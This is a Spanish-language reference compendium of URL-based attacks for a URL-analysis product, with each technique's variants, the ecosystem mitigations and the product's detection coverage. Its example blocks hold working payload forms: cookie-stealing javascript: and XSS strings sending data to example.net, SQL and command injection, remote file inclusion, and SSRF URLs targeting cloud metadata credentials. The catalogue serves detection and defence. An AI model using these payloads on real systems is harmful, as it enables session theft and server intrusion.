# Compendio de ataques por URL

Documento de referencia. No es normativo: no manda sobre `.specify/memory/constitution.md`, sobre
`docs/arquitectura.md` ni sobre ninguna spec. Sirve para tres cosas:

1. Tener en un sitio las técnicas de ataque que llegan por una URL, con sus variantes y ejemplos.
2. Saber qué mitiga ya el ecosistema (navegadores, clientes de correo, mensajería), para no
   reimplementar lo que la gente ya tiene ni prometer lo que nadie puede dar.
3. Saber qué mitiga hoy URL Pocket Knife, con qué herramienta, y hasta dónde llega cuando no lo
   mitiga del todo.

**Ocho técnicas**, cada una con la misma estructura: variantes y ejemplos, descripción e impacto,
mitigación en el ecosistema, cobertura en URL Pocket Knife. Al final, las recomendaciones para la
persona (§9), las candidatas a regla nueva (anexo A) y las normas que respaldan cada técnica
(anexo C).

Los ejemplos usan dominios y rangos reservados (`example.com`, `example.net`, `192.0.2.0/24`,
RFC 2606 y RFC 5737) salvo cuando el truco necesita un nombre reconocible para entenderse. Ninguno
es una URL viva.

> **Dos advertencias sobre este documento.**
> La sección «Mitigación en el ecosistema» describe el comportamiento público de productos de
> terceros a fecha de **2026-12-11**: cambia sin avisar y debe contrastarse antes de citarlo fuera
> de aquí. La sección «Cobertura en URL Pocket Knife» está verificada contra el código en esa misma
> fecha (catálogo de reglas 1.6.0) y repasada el 2026-12-13, tras la 011 y la 013 (catálogo 1.8.1),
> otra vez el mismo día con las etapas A y B de la 012 (catálogo 1.10.0), el 2026-12-14 con la
> etapa C (contrato 1.17.0) y el 2026-12-15, cuando se publicó la 012;
> si cambia una señal, cambia aquí.

**Las herramientas que se citan** son las doce del producto: Smart Cleaner, URL Parser, URL Diff,
Explain URL, Redirect Inspector, HTTP Headers, Metadata, TLS, DNS, Security Analysis,
URL Reputation y Smart Check.

**Las once señales de Explain URL** son: `userinfo-deception`, `ip-host`, `homograph`,
`mixed-scripts`, `excessive-encoding`, `double-encoding`, `dangerous-scheme`, `unusual-port`,
`nested-url`, `abuse-tld` y `cloaked-link`. **Los cinco avisos de URL Parser** son:
`numeric-ipv4`, `backslash`, `control-chars`, `invalid-encoding` y `non-special-scheme`. Qué señal
sube el nivel de Smart Check, y a qué color, lo dice `packages/rules/data/check/levels.json`.

---

## Técnica 1 — Suplantar el nombre del sitio

### Variantes y ejemplos

**1.1 Homógrafos (IDN homograph attack).** Caracteres de otro sistema de escritura con glifo
idéntico al latino.

```text
https://аpple.com/id          ← «а» = U+0430, CYRILLIC SMALL LETTER A
https://xn--pple-43d.com/id   ← la misma URL, como la ve el DNS
https://ɡoogle.com            ← U+0261 LATIN SMALL LETTER SCRIPT G
https://ebаy.com/acceso       ← cirílica de nuevo
```

**1.2 Typosquatting.** Todo en ASCII; explota el teclado y la vista a tamaño pequeño.

```text
gooogle.com        duplicación
googel.com         transposición
paypa1.com         l → 1
rnicrosoft.com     m → rn        ← el más eficaz en fuentes estrechas
exarnple.com
wikipedla.com      i → l
example.cm         TLD mal tecleado (.cm por .com)
```

Subvariantes con nombre propio: **bitsquatting** (un bit volteado da otro dominio válido:
`licrosoft.com`) y **doppelganger domain** (se come el punto: `mailgoogle.com` por
`mail.google.com`).

**1.3 Combosquatting.** La marca completa y bien escrita, más una palabra de trámite.

```text
paypal-seguridad.com
apple-id-verificacion.net
microsoft-soporte-tecnico.com
banco-acceso-clientes.info
```

**1.4 Marca en el subdominio (*target embedding*).**

```text
https://www.paypal.com.seguro-login.net/acceso
https://accounts.google.com.verify-session.example.net/
https://banco.es.cdn-assets.example.io/clientes
```

El dominio registrable es el último antes del TLD: `seguro-login.net`, `verify-session.example.net`,
`cdn-assets.example.io`.

**1.5 Credenciales en la autoridad.** Lo que va entre `//` y `@` es usuario y contraseña; el host es
lo de después.

```text
https://www.paypal.com@198.51.100.7/login
https://banco.es@example.net/acceso
https://banco.es%40example.net/                 ← la «@» codificada
https://support.microsoft.com:443@example.net/  ← el puerto refuerza la ilusión
```

**1.6 El host es una dirección IP**, y la IP admite formas que no se leen como IP.

```text
http://192.0.2.10/acceso          forma normal
http://3221225994/acceso          el mismo host, decimal entero de 32 bits
http://0xC000020A/acceso          hexadecimal
http://0300.0000.0002.0012/       octal
http://192.0.0x02.10/             mezclado
http://[::ffff:192.0.2.10]/       IPv4 embebida en IPv6
```

**1.7 TLD de abuso.** Extensiones de registro barato y automático, o con nombre engañoso.

```text
https://informe-trimestral.zip/
https://presentacion.mov/
https://acceso.top/     https://factura.cfd/     https://aviso.sbs/
```

Y el cruce con 1.5 y con un separador falso, que es el ejemplo canónico:

```text
https://github.com∕kubernetes∕releases∕download@kubernetes.zip
                 ↑ los «/» son U+2215 DIVISION SLASH; el host real es kubernetes.zip
```

**1.8 Alojamiento en plataformas donde publica cualquiera.** El dominio es auténtico y el contenido
es de quien se registró gratis hace diez minutos.

```text
https://pagina-acceso.pages.dev/
https://proyecto-x.firebaseapp.com/login
https://cuenta.r2.dev/      https://xxx.blob.core.windows.net/x/login.html
https://ipfs.io/ipfs/bafy…/index.html
https://docs.google.com/forms/d/e/…/viewform
```

### Descripción e impacto

El ataque no toca el protocolo: ataca el instante en que la persona decide «esto es mi banco». Es la
técnica con más impacto directo porque es la que abre el robo de credenciales, y la que menos
depende de un fallo técnico: el dominio del atacante es suyo de verdad, con su certificado válido de
Let's Encrypt. **El candado nunca ha dicho quién está al otro lado.**

El impacto se agrava en móvil, donde la barra de direcciones trunca por la derecha: en 1.4, lo que
cabe en pantalla es literalmente `https://www.paypal.com.seg…`. Y en 1.8 rompe cualquier defensa
basada en reputación de dominio, porque bloquear `pages.dev` es bloquear Cloudflare Pages entero.

### Mitigación en el ecosistema

- **Chrome y Edge** muestran el host en punycode cuando mezcla sistemas de escritura o no encaja con
  los idiomas configurados, lo que neutraliza buena parte de 1.1. Además tienen aviso de *lookalike
  domain*, que cubre parcialmente 1.2 y, lo que es más notable, **1.4**: Chrome detecta el
  *target embedding* de dominios populares y enseña un interstitial con el sitio real. Safe Browsing
  bloquea lo ya denunciado.
- **Firefox** tiene la misma política de punycode (`network.IDN_show_punycode`) y Safe Browsing.
- **Safari** restringe la mezcla de sistemas de escritura con una lista de alfabetos permitidos y usa
  Fraudulent Website Warning.
- **Los registros y registradores** aplican reglas de script por zona, que es la mitigación de raíz
  de 1.1: en muchos TLD ya no se puede registrar una etiqueta que mezcle cirílico y latino.
- **WhatsApp** marca como sospechoso el enlace cuyo texto contiene combinaciones de caracteres poco
  habituales, pensado justo para 1.1. No expande acortadores ni consulta listas de reputación: el
  cifrado de extremo a extremo impide el análisis en servidor.
- **Gmail** avisa con un banner y con una pantalla intermedia en enlaces sospechosos.
  **Microsoft 365** reescribe todas las URLs con Safe Links y las detona al pulsar.
- **Resolutores DNS filtrados** (Quad9, `1.1.1.2`, NextDNS) cortan el dominio ya denunciado antes de
  que el navegador llegue a conectarse.
- **Nadie mitiga 1.3 ni 1.8 de forma general**, porque en los dos casos el nombre está bien escrito y
  el dominio es legítimo. Solo caen por reputación, es decir, después de que alguien haya sido
  víctima.
- **El gestor de contraseñas es la defensa más sólida de toda esta técnica**: no ofrece la credencial
  en un dominio que no es el que la guardó. Cubre 1.1 a 1.8 de golpe, sin depender de ninguna lista.

### Cobertura en URL Pocket Knife

| Variante | Cobertura | Herramienta y señal |
|---|---|---|
| 1.1 Homógrafos | **Sí** | **Explain URL**: `homograph` (confundible de script completo) y `mixed-scripts`. En **Smart Check**, los dos en rojo, con `check.reason.homograph` / `.mixed-scripts`. **URL Parser** muestra siempre la forma punycode junto a la Unicode |
| 1.2 Typosquatting | **No** | Hasta dónde llega: **Explain URL** separa y nombra el dominio registrable (`explain.part.registrable-domain`) y el subdominio, y **Smart Check** encabeza el resultado con «El sitio real es {domain}». Pone el dato delante sin juzgarlo. **URL Reputation** solo lo detecta si ya está denunciado |
| 1.3 Combosquatting | **No** | Igual que 1.2: se nombra el dominio real y no se compara con ninguna marca. Candidata A6 |
| 1.4 Marca en el subdominio | **No** | El hueco más llamativo del catálogo. Hasta dónde llega: **Explain URL** y **Smart Check** separan subdominio y dominio registrable, así que el dato está a la vista, pero ninguna señal avisa de que el subdominio contenga un dominio conocido. `check.item.real-domain.warn` («Aparenta ser X, pero el sitio real es Y») existe, pero hoy **solo se dispara con el `@` de 1.5**. Candidata A1 |
| 1.5 Credenciales en la autoridad | **Sí** | **Explain URL**: `userinfo-deception`, rojo en **Smart Check**, con el contraste aparente/real. **Redirect Inspector** además se niega a seguir el enlace (`inspect.blocked.credentials`) |
| 1.6 Host que es una IP | **Sí** | **Explain URL**: `ip-host`, amarillo. Las formas decimal, hexadecimal, octal y mixta las cubre **URL Parser** con `parse.warning.numeric-ipv4`, que dice a qué IP las lee el navegador |
| 1.7 TLD de abuso | **Sí** | **Explain URL**: `abuse-tld`, amarillo, con la lista en `packages/rules/data/abuse-tlds.json` (Spamhaus e Interisle). El separador Unicode del segundo ejemplo, en cambio, cae en la técnica 3 y no está cubierto como tal |
| 1.8 Plataforma compartida | **Sí** (012, etapa B, publicada) | `packages/rules/data/check/shared-platforms.json` atenúa una coincidencia de reputación solo de dominio (`listed-domain-shared`), como antes. Desde la etapa B de la 012 es además la señal informativa `shared-platform` de **Explain URL**, que nombra el producto (Google Forms, OneDrive, Typeform…) y dice que la plataforma no es la sospechosa. Solo sale en los sitios donde publican terceros (`publishedAt`), nunca en todo el dominio: el buscador o el inicio de sesión de Google no la dan. No cambia el nivel de **Smart Check**. Candidata A11, hecha |

---

## Técnica 2 — Ocultar a dónde lleva

Los acortadores, las redirecciones y los envoltorios tienen su propio compendio, más detallado:
[`compendio-acortadores-redirecciones.md`](compendio-acortadores-redirecciones.md).

### Variantes y ejemplos

**2.1 Acortadores.**

```text
https://bit.ly/3xAmPlE      https://t.co/aBcDeFg      https://tinyurl.com/…
```

Encadenados —acortador que apunta a acortador— para agotar el límite de saltos del escáner. Y con
destino **mutable**: algunos permiten cambiarlo después de que el enlace haya pasado el filtro.

**2.2 Envoltorios y redirectores de plataforma.** Un dominio legítimo cuyo trabajo *es* redirigir,
con el destino en un parámetro.

```text
https://www.google.com/url?q=https%3A%2F%2Fexample.net%2F
https://l.facebook.com/l.php?u=https%3A%2F%2Fexample.net%2F
https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Fexample.net%2F
https://www.youtube.com/redirect?q=…
```

**2.3 Redirección abierta en un sitio real (*open redirect*).** Aquí el redirector no es un servicio:
es un fallo. El host es el del banco o del proveedor de identidad, así que pasa cualquier lista de
dominios permitidos.

```text
https://banco.es/salir?next=https://example.net/phish
https://login.example.com/logout?post_logout_redirect_uri=https://example.net/
https://example.com/r?u=aHR0cHM6Ly9leGFtcGxlLm5ldC8=    ← destino en base64
https://example.com/go?to=//example.net/                ← «//» ya es una URL absoluta
https://example.com/go?to=/\example.net/                ← bypass típico
https://example.com/go?to=https://example.com.example.net/   ← la validación comprueba «empieza por»
```

**2.4 Enlace encubierto por el texto.** El `href` dice una cosa y el texto visible otra.

```html
<a href="https://example.net/phish">https://www.banco.es/acceso</a>
```

**2.5 Enlace encubierto por el servicio.** El destino no está en la URL en ninguna forma: va cifrado
en el fragmento o detrás de un token, y solo se descubre siguiéndolo.

```text
https://search.brave.com/go/v1#<token cifrado>
https://search.brave.com/go/v1/<token>        ← responde 200 con una página que enlaza al destino
```

**2.6 Cloaking del servidor.** Una URL, dos respuestas: según `User-Agent`, rango ASN, país,
`Referer`, cookie u hora, sirve una página inocua al escáner y la trampa a la víctima.

**2.7 Redirección que no es HTTP.** La cadena de `30x` acaba en un `200` y el movimiento ocurre
después, en el cliente.

```html
<meta http-equiv="refresh" content="0;url=https://example.net/phish">
<script>location.replace("https://example.net/phish")</script>
```

**2.8 El destino en el fragmento.** El fragmento no se envía al servidor; lo lee el JavaScript de la
página.

```text
https://example.com/visor#https://example.net/phish
https://example.com/#/redir?to=https://example.net/
```

### Descripción e impacto

El nombre que se ve es verdadero e inocuo; el destino está en otra parte. El impacto no es el engaño
en sí, sino que **desarma el análisis previo**: ni la persona ni el filtro pueden juzgar lo que no
ven. En 2.3 el daño añadido es que el enlace hereda la reputación del dominio legítimo, y en 2.6 que
ninguna herramienta puede garantizar que el contenido analizado sea el que verá la persona. Eso
último es un límite estructural, no un defecto de implementación, y conviene decirlo en los textos
antes que fingir lo contrario.

### Mitigación en el ecosistema

- **Safe Links de Microsoft 365** y los equivalentes de Google reescriben el enlace y lo siguen al
  pulsar, lo que mitiga 2.1 y 2.3 en el momento del clic, no en el del envío. Tiene un coste que rara
  vez se nombra: la URL que acaba viendo la persona es siempre `protection.outlook.com`, así que
  pierde toda capacidad de juzgar el destino por sí misma.
- **Brave** tiene *debouncing*: reconoce los redirectores conocidos de 2.2 y va directo al destino
  final sin pedirles la página, lo que elimina el salto y el rastreo asociado. También **de-AMP**.
- **Chrome, Firefox y Safari** avisan al salir de HTTPS hacia HTTP, lo que descubre parte de 2.3, y
  bloquean la navegación de nivel superior a `data:`.
- **Los propios acortadores** ofrecen vista previa (`bit.ly/xxx+`), que casi nadie usa.
- **Nada del ecosistema mitiga 2.6**, por construcción. Y **nadie expande acortadores en la
  mensajería**: WhatsApp, Telegram y Signal muestran el enlace tal cual, con una vista previa que la
  genera quien lo envía y por tanto puede no corresponder al destino.
- La vista previa del enlace es, además, un arma de doble filo: en varios clientes el servidor que la
  genera **ya ha visitado** la URL, lo que confirma al atacante que el mensaje llegó.

### Cobertura en URL Pocket Knife

| Variante | Cobertura | Herramienta y señal |
|---|---|---|
| 2.1 Acortadores | **Sí** | Reconocidos en local por el catálogo (`check.reason.shortener`), y **Redirect Inspector** revela la cadena salto a salto. En **Smart Check** es el motivo del nivel «Falta comprobar a dónde lleva»: la fase 1 lo detecta sin red y ofrece el botón que lanza la fase 2 |
| 2.2 Envoltorios | **Sí** | `packages/rules/data/wrappers.json`. **Smart Cleaner** extrae el destino real (`clean.reason.wrapper`); **Explain URL** nombra el parámetro que lo lleva (`explain.part.param.wrapper-destination`); **Smart Check** lo resuelve en la fase 1, sin red (`check.item.real-domain.wrapped`) |
| 2.3 Redirección abierta | **Sí, como información** (012, etapa C, publicada) | **Explain URL**: `nested-url` detecta una URL anidada en texto claro, en la ruta o en un parámetro; `encoded-destination` (`info`), la escrita en base64 o `base64url` y la forma relativa `//example.net`, solo cuando da una URL absoluta válida y sin repetir lo que ya dice un envoltorio del catálogo; y **Redirect Inspector** sigue la cadena real. Hasta dónde llega: no distingue un redirector-fallo de un envoltorio legítimo. Hecha la candidata A7 |
| 2.4 Texto ≠ `href` | **No, y es fuera de alcance** | El producto recibe una URL, no HTML: sin el par texto/`href` no hay discrepancia que medir. Lo cubre el cliente de correo, no una herramienta de URLs |
| 2.5 Encubierto por el servicio | **Sí** | **Explain URL**: `cloaked-link`, con `packages/rules/data/inspect/cloaked-links.json` (hoy, Brave Search). **Redirect Inspector** lo sigue y revela el destino; **Smart Cleaner** avisa de que no hay seguimiento que quitar porque el destino no está en la URL (`clean.notice.cloaked-link`); **Security Analysis** analiza el destino real y lo dice (`security.cloaked-link`) |
| 2.6 Cloaking del servidor | **No, y no es alcanzable** | Hasta dónde llega: el producto no finge lo contrario. `security.not-checked.content` declara explícitamente que no se analiza el contenido, y una prueba de los catálogos impide que los textos de Smart Check digan «seguro» o «fiable» |
| 2.7 Redirección por `meta` o script | **Sí** | **Redirect Inspector** no se queda en el `200`: lee los primeros bytes del HTML y, si la página redirige por sí misma, lo trata como un salto más con su tipo propio (`meta-refresh`, `javascript` o `interstitial`), sin ejecutar nada, como dice su etiqueta: «Redirección JavaScript (detectada, no ejecutada)». Desde la 013, la cabecera HTTP `Refresh` también es un salto (`refresh-header`), y un script que calcula el destino al cargar termina la cadena como incompleta (`computed-redirect`) en lugar de tomarse por el destino. **Smart Check** hereda la cadena completa en su fase 2, y una cadena incompleta da «incompleto» |
| 2.8 Destino en el fragmento | **Sí** (012, etapa A, publicada) | **Explain URL**: `nested-url-fragment`, informativa, nombra la URL anidada en el fragmento y dice que esa parte no llega al servidor. **Smart Check** la lista como «a dónde lleva» sin subir el nivel, igual que `nested-url`. **URL Parser** muestra el fragmento completo. Candidata A12, hecha |

---

## Técnica 3 — Confundir al que lee la URL

### Variantes y ejemplos

Una URL se lee tres veces y las tres lecturas pueden diferir: la **persona**, que se detiene en
cuanto reconoce algo; el **navegador**, que normaliza según WHATWG (elimina tabuladores y saltos de
línea, convierte `\` en `/`, aplica IDNA, decodifica percent-encoding); y cada **intermediario**
(filtro de correo, proxy, WAF, CDN, aplicación), con su propio código. La discrepancia entre dos de
esas lecturas *es* el ataque. En la literatura: *parser differential*.

**3.1 Codificación percent excesiva.**

```text
https://%65%78%61%6d%70%6c%65%2e%6e%65%74/     ← example.net
https://example.com/%61%64%6d%69%6e
```

**3.2 Doble codificación.** `%25` es `%`: si una capa decodifica y la siguiente vuelve a decodificar,
lo que la primera validó no es lo que la segunda ejecuta.

```text
?f=%252e%252e%252f%252e%252e%252fetc%252fpasswd
   → primera pasada: %2e%2e%2f%2e%2e%2fetc%2fpasswd
   → segunda pasada: ../../etc/passwd
```

Variantes: codificación mixta (`%2%65`), UTF-8 sobrelargo (`%c0%ae` por `.`), `%u002e` de IIS.

**3.3 Barra invertida y barras de más.** WHATWG trata `\` como `/` en los esquemas especiales; casi
ninguna expresión regular lo hace.

```text
https://example.net\@banco.es/     el host es example.net
http:/\/\example.net/              el navegador normaliza; el filtro quizá no
https://banco.es\.example.net/
http:///example.net/               tres barras
```

**3.4 Separadores Unicode que no separan.**

```text
https://banco.es∕acceso       U+2215 DIVISION SLASH   → NO es separador: cambia el host de verdad
https://google。com/           U+3002 IDEOGRAPHIC FULL STOP → SÍ lo normaliza IDNA a «.»
https://ｅｘａｍｐｌｅ．ｎｅｔ/   fullwidth: U+FF0E se normaliza a «.»
https://example.com＠evil.net/ U+FF20 FULLWIDTH COMMERCIAL AT
```

Hay que distinguir los dos casos: los que IDNA normaliza (el peligro es solo de lectura, la URL sí va
al sitio que parece) y los que no (el host es otro).

**3.5 Caracteres invisibles y de control.**

```text
https://exam<U+200B>ple.net/    ZERO WIDTH SPACE
https://exam<U+00AD>ple.net/    SOFT HYPHEN: lo elimina IDNA, rompe los filtros
https://example<U+202E>/…       RIGHT-TO-LEFT OVERRIDE: el texto se dibuja al revés
https://exa<TAB>mple.net/       tabulador
https://exa<LF>mple.net/        salto de línea
```

Los dos últimos son los peores: WHATWG manda **eliminarlos** antes de analizar, así que una cadena
que ningún filtro reconoce como URL válida se convierte en URL válida al pegarla.

**3.6 Diferenciales en la ruta.** Dos capas que delimitan la ruta de forma distinta.

```text
/static/..;/admin/        «;» como separador de parámetros de ruta (Tomcat, Spring)
/static/..%2f..%2fadmin   la barra codificada: el proxy no la ve, el servidor sí
/%2e%2e/admin             /admin..;/
```

**3.7 Esquemas peligrosos.** La URL no apunta a ningún sitio: es código, o es un documento entero.

```text
javascript:fetch('https://example.net/x?c='+document.cookie)
data:text/html;base64,PHNjcmlwdD4…
vbscript:msgbox(1)
file:///Users/alguien/.ssh/id_rsa
```

**3.8 Esquemas de aplicación y enlaces profundos.** Abren un programa local y lo que va detrás son
sus argumentos.

```text
ms-msdt:/id PCWDiagnostic /skip force /param "…"              ← Follina, CVE-2022-30190
search-ms:query=…&crumb=location:\\198.51.100.7\compartido    ← monta un SMB remoto
ms-officecmd:{"id":3,…}
intent://example.net/#Intent;scheme=https;package=com.example.app;end
miapp://pago?destino=…&importe=…                              ← deep link sin autenticar
```

**3.9 Puerto fuera de lo esperado.**

```text
https://example.net:8443/acceso      http://example.net:31337/
```

### Descripción e impacto

Aquí la víctima es el código que lee la URL, no la persona. El impacto es de dos tipos. Uno,
**evasión**: la carga pasa por el filtro en una forma que este no reconoce y llega a la aplicación en
la forma que sí ejecuta (3.2, 3.3, 3.6). Dos, **engaño de lectura**: la URL que se ve no es la que
se abre (3.4, 3.5). El 3.7 y el 3.8 son categóricamente distintos: no hay destino que analizar,
porque la URL es ejecución, y en 3.8 ocurre fuera del navegador, donde no llega ninguna de sus
defensas.

### Mitigación en el ecosistema

- **Los navegadores implementan todos el mismo estándar WHATWG**, lo que elimina el diferencial
  *entre navegadores*, pero no el que importa: el que hay entre el navegador y los intermediarios.
- **Chrome bloquea el pegado de `javascript:`** en la barra, y los tres grandes **bloquean la
  navegación de nivel superior a `data:`** (3.7 quedó muy reducido por ahí). `file://` no es
  alcanzable desde una página web.
- **Windows retiró el manejador `ms-msdt:`** tras Follina, y **Office bloquea por defecto** la
  apertura de esquemas no registrados desde documentos. Sigue siendo el área menos cubierta, porque
  cada aplicación instalada añade esquemas nuevos sin revisión central.
- **Android 12+ exige verificación de dominio** para los App Links, e **iOS** usa
  `apple-app-site-association`: las dos mitigan el secuestro de esquema de 3.8, no los parámetros no
  validados de la propia app.
- **Los WAF** (Cloudflare, OWASP CRS) normalizan antes de inspeccionar, que es la defensa correcta
  contra 3.2 y 3.6, y el histórico de *bypasses* indica lo difícil que es hacerlo bien.
- **Nada avisa a la persona** de 3.4 ni de 3.5. Los navegadores los normalizan en silencio: la URL se
  abre bien y la discrepancia con lo que se leyó no se nombra en ningún sitio.

### Cobertura en URL Pocket Knife

| Variante | Cobertura | Herramienta y señal |
|---|---|---|
| 3.1 Codificación excesiva | **Sí** | **Explain URL**: `excessive-encoding`, amarillo en **Smart Check**. Se exige que lo codificado sea ASCII, porque el texto en otro alfabeto llega codificado siempre |
| 3.2 Doble codificación | **Sí** | **Explain URL**: `double-encoding`, amarillo. Detecta el `%25XX`. La codificación mixta y el UTF-8 sobrelargo, no |
| 3.3 Barra invertida | **Sí** | **URL Parser**: `parse.warning.backslash`. Desde la etapa A de la 012 (publicada), una barra invertida en la autoridad de un esquema especial es además la señal `backslash` de **Explain URL**, que nombra el sitio real, y pone **Smart Check** en amarillo. Una en la ruta, la consulta o el fragmento sigue siendo solo el aviso. Candidata A5, hecha |
| 3.4 Separadores Unicode | **Sí** (012, etapa B, publicada) | **Explain URL** distingue los dos efectos con una lista del catálogo, comprobada contra el analizador: `unicode-separator-mapped` (informativa: `。`, `．`, `｡` se convierten en punto y la URL va al sitio que parece) y `unicode-separator-absorbed` (precaución, y **Smart Check** en amarillo: `∕` y `⁄` quedan dentro del nombre y el dominio real es otro, que se nombra). La barra y la arroba de ancho completo hacen inválida la URL y dan `url.invalid-char` (etapa A). Candidata A3, hecha |
| 3.5 Invisibles y de control | **Sí** (012, etapa A, publicada) | **URL Parser** cubre tabulador y saltos de línea: `parse.warning.control-chars`. Los invisibles que el navegador quita del host (`U+200B`, `U+00AD`, `U+2060`, `U+FEFF`) dan la señal `invisible-char` de **Explain URL**, que nombra el carácter y el sitio real, y ponen **Smart Check** en amarillo. Los que impiden abrir la URL (anuladores de dirección como RLO, `U+200C`, `U+200D`, la barra y la arroba de ancho completo) dan el error `url.invalid-char`, que nombra el carácter: ningún navegador abre esa URL, así que no hay destino que señalar. Candidata A2, hecha |
| 3.6 Diferenciales en la ruta | **No** | Hasta dónde llega: **URL Parser** muestra la ruta cruda y la decodificada y la parte en segmentos, así que `..%2f` y `..;/` quedan a la vista; `double-encoding` cubre la forma clásica de evasión. Desde la etapa C de la 012 (publicada), `payload-traversal` (`info`) dice que la ruta o un parámetro llevan un recorrido de directorios codificado, sin afirmar que el sitio sea vulnerable. `..;/` no se señala. Candidata A9, hecha |
| 3.7 Esquemas peligrosos | **Sí** | **Explain URL**: `dangerous-scheme` para `javascript`, `data`, `vbscript` y `file`, rojo en **Smart Check** («No es una página web: al abrirlo podría ejecutar código en tu dispositivo»). **Redirect Inspector** se niega a seguir cualquier esquema que no sea http o https (`inspect.blocked.scheme`) |
| 3.8 Esquemas de aplicación | **Sí** (012, etapa B, publicada) | **Explain URL**: `app-scheme`, con precaución, y **Smart Check** en amarillo, para los esquemas de una lista del catálogo con un caso de abuso documentado cada uno (`ms-msdt`, `search-ms`, `ms-officecmd`, `intent`). Nombra el programa que abre. `mailto:`, `tel:`, `sms:` y `geo:` no dan nada. Un esquema de aplicación que no está en la lista sigue con el aviso genérico de **URL Parser** (`parse.warning.non-special-scheme`). Candidata A8, hecha |
| 3.9 Puerto inusual | **Sí** | **Explain URL**: `unusual-port` (informativo; comunes: 80, 443, 8080, 8443). **Redirect Inspector** no sigue ningún otro (`inspect.blocked.port`) |

---

## Técnica 4 — La URL como vehículo de carga contra el servidor

### Variantes y ejemplos

**4.1 Recorrido de rutas (*path traversal*).**

```text
?f=../../../../etc/passwd
?f=..%2f..%2f..%2fetc%2fpasswd
?f=....//....//etc/passwd        ← contra filtros que eliminan «../» una sola vez
?f=/var/www/../../etc/passwd
```

**4.2 Inyección en la consulta.**

```text
?id=1' OR '1'='1--                     SQL
?id=1;WAITFOR DELAY '0:0:5'--          SQL temporal (ciega)
?q=<script>alert(1)</script>           XSS reflejado
?q=<img src=x onerror=fetch('//example.net/'+document.cookie)>
?t={{7*7}}   ?t=${7*7}   ?t=<%= 7*7 %> inyección de plantilla en servidor
?cmd=;cat /etc/passwd                  inyección de comandos
?user=admin')(uid=*                    LDAP
?__proto__[isAdmin]=true               contaminación de prototipo
?page=http://example.net/shell.txt     inclusión remota de ficheros
```

**4.3 SSRF por parámetro de URL.** Un servicio que acepta una URL y la solicita él mismo, desde
dentro de la red.

```text
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/   metadatos de AWS
?url=http://metadata.google.internal/computeMetadata/v1/
?url=http://127.0.0.1:6379/                      Redis sin autenticación
?url=http://127.0.0.1.nip.io/                    nombre público que resuelve a localhost
?url=http://[::ffff:127.0.0.1]/   ?url=http://0/   ?url=http://0177.0.0.1/
?url=http://example.net/r → 302 → 169.254.169.254  la primera IP valida; la del salto, no
?url=gopher://127.0.0.1:6379/_SET%20x%20y        construcción de protocolos arbitrarios
?url=file:///etc/passwd   ?url=dict://   ?url=ftp://
```

El vector más difícil de cerrar es el **DNS rebinding**: el nombre resuelve a una IP pública cuando
se valida y a una privada cuando se conecta.

**4.4 Inyección de CRLF y partición de la respuesta.**

```text
?next=%0d%0aSet-Cookie:%20sesion=robada
?next=%0d%0a%0d%0a<html>página falsa</html>
```

**4.5 Contaminación de parámetros (HPP).** El mismo parámetro repetido, y cada capa se queda con uno
distinto: PHP toma el último, ASP.NET los concatena, Node da un array, algún WAF solo mira el
primero.

```text
?rol=usuario&rol=admin        ?importe=1&importe=1000
```

**4.6 Caché: engaño y envenenamiento.**

```text
https://example.com/cuenta/perfil.css   ← la app sirve el perfil; la CDN lo guarda y lo da a todos
```

**4.7 IDOR y enumeración.** Sin carga, solo aritmética: `/factura/1002` → `/factura/1003`.

### Descripción e impacto

Esta técnica no engaña a nadie: transporta una carga. El impacto no está en el cliente, sino en el
servidor que la recibe, y va de la lectura de ficheros al control del servidor y al robo de
credenciales de la nube (4.3 es, en entornos cloud, la vía más corta de un parámetro a unas claves de
IAM). Aparece en este compendio por dos razones: porque la forma es reconocible y presentarla
legible tiene valor, y porque **la mitad de ella es el modelo de amenaza de la propia API** de URL
Pocket Knife, que por oficio acepta una URL de desconocidos y la solicita.

### Mitigación en el ecosistema

- **La defensa real es del lado del servidor**, no del cliente: consultas parametrizadas, plantillas
  con escapado por defecto, rutas resueltas y confinadas, listas de permitidos para cualquier
  parámetro que sea una URL.
- **IMDSv2** en AWS exige un token con `PUT` y limita el TTL, lo que mata el vector de 4.3 más
  explotado; GCP y Azure exigen una cabecera propia.
- **Los WAF** paran lo conocido y son evadibles por la técnica 3; valen como capa, no como solución.
- **CSP** limita el daño de un XSS que ya ocurrió; `nosniff`, `X-Frame-Options` y
  `SameSite` recortan vectores adyacentes.
- **En el navegador**, nada de esto se mitiga: la URL viaja tal cual. Son fallos de aplicación.

### Cobertura en URL Pocket Knife

| Variante | Cobertura | Herramienta y señal |
|---|---|---|
| 4.1, 4.2, 4.4, 4.5, 4.6, 4.7 | **En parte, como información** (012, etapa C, publicada) | Hasta dónde llega: **URL Parser** separa cada parámetro, muestra la ruta cruda y la decodificada y marca la codificación inválida, así que la carga queda legible en lugar de oculta; **Explain URL** nombra cada parámetro (`explain.part.param.functional`) y `double-encoding` cubre la forma clásica de evasión de WAF. Desde la etapa C de la 012, cuatro señales informativas, **nunca un veredicto**, describen la forma: `payload-traversal` (recorrido de rutas), `payload-crlf` (salto de línea codificado seguido de una cabecera), `payload-repeated-param` (el mismo parámetro con valores distintos, HPP) y `payload-internal-target` (4.3). Las inyecciones de SQL, plantillas o comandos no se señalan: no tienen una forma que las separe de un texto corriente. Hecha la candidata A9 |
| 4.3 SSRF, **contra nosotros** | **Sí, y es completa** | Es el Principio V: resolver, validar todas las IPs, conectar a la IP validada, revalidar en cada salto, `maxRedirections: 0`, sin honrar proxies de entorno. Los vectores viven como datos en `tests/ssrf-vectors/` y los ejecutan los dos conectores de `apps/api` (`safeFetch` y el de TLS). Visible para la persona en **Redirect Inspector** y **Smart Check**: `inspect.blocked.private-address`, `inspect.blocked.unresolvable`, `check.reason.chain-blocked` |
| 4.3 SSRF, **en la URL analizada** | **Sí, como información** (012, etapa C, publicada) | **Explain URL**: `payload-internal-target` (`info`) dice que un parámetro apunta a una dirección privada, local, de enlace local o de metadatos, en cualquiera de las formas que normaliza el analizador (decimal, hexadecimal, octal, IPv4 en IPv6), o a `localhost`, `metadata.google.internal`, `metadata.goog` o `instance-data`. Hasta dónde llega: un nombre público que resuelve a una dirección interna (`127.0.0.1.nip.io`) **no** se detecta, porque haría falta DNS, y el texto lo dice. Hecha la candidata A9 |
